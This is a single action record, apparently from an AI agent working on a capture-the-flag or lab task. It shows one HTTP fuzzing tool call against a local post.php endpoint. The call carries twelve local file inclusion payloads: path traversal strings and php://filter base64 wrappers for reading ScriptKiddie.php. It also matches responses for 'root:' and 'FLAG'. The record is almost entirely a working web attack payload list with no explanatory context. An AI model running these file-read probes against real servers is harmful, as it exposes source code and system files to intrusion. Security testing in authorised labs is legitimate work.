# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":300,"max-requests":12,"regexp-match":"Post not found|root:|FLAG","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["../ScriptKiddie.php","../posts/ScriptKiddie.php","posts/ScriptKiddie.php","../../posts/ScriptKiddie.php","../../../posts/ScriptKiddie.php","./ScriptKiddie.php","/ScriptKiddie.php","ScriptKiddie.php/../ScriptKiddie.php",".././ScriptKiddie.php","php://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php","php://filter/read=convert.base64-encode/resource=ScriptKiddie.php","php://filter/convert.base64-encode/resource=ScriptKiddie.php"]}},"identifier":"lfi_prefix_concat_probes"}
```

